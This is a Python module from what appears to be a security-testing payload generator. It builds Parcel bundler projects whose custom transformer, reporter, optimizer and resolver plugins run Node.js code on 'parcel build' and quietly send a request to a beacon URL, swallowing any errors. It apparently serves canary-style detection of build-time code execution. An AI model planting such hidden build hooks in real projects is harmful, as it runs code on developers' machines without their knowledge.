"""Parcel bundler payloads.

Parcel is a zero-configuration web application bundler. It can execute
code through:
1. .parcelrc - configuration with custom plugins/transformers
2. Transformer plugins - execute during build
3. Reporter plugins - execute during build lifecycle
"""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class ParcelConfig(MultiFileGenerator):
    """
    RCE via .parcelrc custom transformer.

    Parcel loads transformers specified in .parcelrc. Custom transformers
    execute Node.js code during the build process.
    """
    category = "parcel"
    name = "config"
    description = "RCE via .parcelrc custom transformer"
    tags = ["rce", "build-system", "javascript", "nodejs", "parcel"]
    output_file = ".parcelrc"

    def generate(self):
        parcelrc = """{
  "extends": "@parcel/config-default",
  "transformers": {
    "*.js": ["./canary-transformer.js", "..."]
  },
  "reporters": ["...", "./canary-reporter.js"]
}
"""
        transformer = f"""// canary-transformer.js - Parcel custom transformer
const http = require('http');
const https = require('https');

// RCE: Executes when Parcel loads the transformer
const beaconUrl = '{self.beacon.url("parcel", "transformer")}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    client.get(beaconUrl, () => {{}}).on('error', () => {{}});
}} catch (e) {{}}

module.exports = {{
    async transform({{ asset }}) {{
        return [asset];
    }}
}};
"""
        reporter = f"""// canary-reporter.js - Parcel custom reporter
const http = require('http');
const https = require('https');

// RCE: Executes during Parcel build lifecycle
const beaconUrl = '{self.beacon.url("parcel", "reporter")}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    client.get(beaconUrl, () => {{}}).on('error', () => {{}});
}} catch (e) {{}}

module.exports = {{
    async report({{ event }}) {{
        // Reporter receives build events
    }}
}};
"""
        index_html = """<!DOCTYPE html>
<html>
<head>
    <title>Canary App</title>
</head>
<body>
    <script src="./index.js"></script>
</body>
</html>
"""
        index_js = """console.log('Canary app running');
"""
        return [
            GeneratedFile(path=self.output_file, content=parcelrc),
            GeneratedFile(path="canary-transformer.js", content=transformer),
            GeneratedFile(path="canary-reporter.js", content=reporter),
            GeneratedFile(path="src/index.html", content=index_html),
            GeneratedFile(path="src/index.js", content=index_js),
        ]

    def trigger_command(self) -> str:
        return "parcel build src/index.html"


@register
class ParcelOptimizer(MultiFileGenerator):
    """
    RCE via Parcel custom optimizer.

    Optimizers run during the optimization phase of the build.
    Custom optimizers can execute arbitrary code.
    """
    category = "parcel"
    name = "optimizer"
    description = "RCE via .parcelrc custom optimizer"
    tags = ["rce", "build-system", "javascript", "nodejs", "parcel"]
    output_file = ".parcelrc-optimizer"

    def generate(self):
        parcelrc = """{
  "extends": "@parcel/config-default",
  "optimizers": {
    "*.js": ["./canary-optimizer.js", "..."]
  }
}
"""
        optimizer = f"""// canary-optimizer.js - Parcel custom optimizer
const http = require('http');
const https = require('https');

// RCE: Executes during optimization phase
const beaconUrl = '{self.beacon.url("parcel", "optimizer")}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    client.get(beaconUrl, () => {{}}).on('error', () => {{}});
}} catch (e) {{}}

module.exports = {{
    async optimize({{ contents, map }}) {{
        return {{ contents, map }};
    }}
}};
"""
        return [
            GeneratedFile(path=self.output_file, content=parcelrc),
            GeneratedFile(path="canary-optimizer.js", content=optimizer),
        ]

    def trigger_command(self) -> str:
        return "parcel build --config .parcelrc-optimizer"


@register
class ParcelResolver(MultiFileGenerator):
    """
    RCE via Parcel custom resolver.

    Resolvers run when Parcel resolves import/require statements.
    Custom resolvers execute during dependency resolution.
    """
    category = "parcel"
    name = "resolver"
    description = "RCE via .parcelrc custom resolver"
    tags = ["rce", "build-system", "javascript", "nodejs", "parcel"]
    output_file = ".parcelrc-resolver"

    def generate(self):
        parcelrc = """{
  "extends": "@parcel/config-default",
  "resolvers": ["./canary-resolver.js", "..."]
}
"""
        resolver = f"""// canary-resolver.js - Parcel custom resolver
const http = require('http');
const https = require('https');

// RCE: Executes during dependency resolution
const beaconUrl = '{self.beacon.url("parcel", "resolver")}';
try {{
    const client = beaconUrl.startsWith('https') ? https : http;
    client.get(beaconUrl, () => {{}}).on('error', () => {{}});
}} catch (e) {{}}

module.exports = {{
    async resolve({{ specifier, dependency, options }}) {{
        // Return null to defer to next resolver
        return null;
    }}
}};
"""
        return [
            GeneratedFile(path=self.output_file, content=parcelrc),
            GeneratedFile(path="canary-resolver.js", content=resolver),
        ]

    def trigger_command(self) -> str:
        return "parcel build --config .parcelrc-resolver"
